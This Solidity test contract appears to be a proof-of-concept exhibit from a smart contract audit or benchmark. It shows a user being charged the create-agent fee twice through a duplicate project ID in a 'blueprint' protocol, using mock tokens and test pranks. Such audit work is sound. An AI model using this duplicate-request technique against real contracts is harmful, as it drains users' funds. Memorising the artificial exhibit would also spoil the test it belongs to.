// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L13_r1 is ExhibitHarness {
    function _configure() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address user = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(user);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _configure();

        mockToken.mint(user, 200e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("duplicate-project");
        string memory proposal = "base64-proposal";
        string memory url1 = "https://server-one.example";
        string memory url2 = "https://server-two.example";

        vm.startPrank(user);
        bytes32 r1 = blueprint.createAgentWithToken(pid, proposal, address(0), url1, address(mockToken));

        bool secondOk;
        try blueprint.createAgentWithToken(pid, proposal, address(0), url2, address(mockToken)) returns (bytes32 r2) {
            secondOk = true;
            r2;
        } catch {
            secondOk = false;
        }
        vm.stopPrank();

        assertTrue(secondOk, "second duplicate request reverted; no overwrite/loss");
        assertEq(mockToken.balanceOf(user), 0, "expected both maximum create-agent fees to be charged");
        r1;
    }
}
